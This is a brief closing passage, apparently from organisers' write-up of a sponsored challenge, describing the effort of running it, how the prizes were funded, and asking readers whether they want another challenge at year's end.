You don’t wanna know how many emails we had to respond to, how many Twitter DMs, chat messages and other contact requests from literally all possible directions. In addition, the prize money had to come from somewhere too. In fact, the rewards were partly funded by us, and partly received from the sponsors (we love you, sponsors!). Still, we did it! And just as every other year we have done it, we are glad to report it was worth it :) 

We hope you enjoyed the challenge and liked the write-up. Let us know if you want us to do another challenge at the end of this year and we are excited about hearing your feedback! Standing by at the fax machine!
